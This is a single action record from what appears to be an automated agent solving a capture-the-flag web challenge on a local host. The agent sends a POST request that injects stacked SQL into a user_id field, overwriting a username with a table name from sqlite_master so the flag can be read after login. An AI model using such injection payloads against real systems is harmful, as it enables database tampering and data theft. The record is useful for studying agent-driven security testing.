# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 若UPDATE生效则username被覆写为flag或表结构，登录后可在Welcome字段看到","directly_call_identifier":"extract_flag_via_update_username","directly_call_tool_name":"do_http_request","directly_call_tool_params":"{\"https\": \"auto\", \"method\": \"POST\", \"post-params\": \"username=test\u0026user_id=10032' OR '1'='1'; UPDATE users SET username=(SELECT name FROM sqlite_master WHERE type='table' LIMIT 1 OFFSET 0) WHERE user_id=10032--\u0026password=hacked2\", \"redirect-times\": 0, \"regexp-match\": \"(flag\\\\{|error|SQL|syntax|dashboard)\", \"show-request\": \"yes\", \"timeout\": 10, \"url\": \"http://127.0.0.1:32804/password/test\"}","next_movements":[{"id":"verify_or_update_effect","op":"done"},{"content":"通过OR+UPDATE将数据库表名/flag写入username字段，再用hacked2登录查看渲染结果","id":"extract_flag_via_update","op":"add"}]}
```

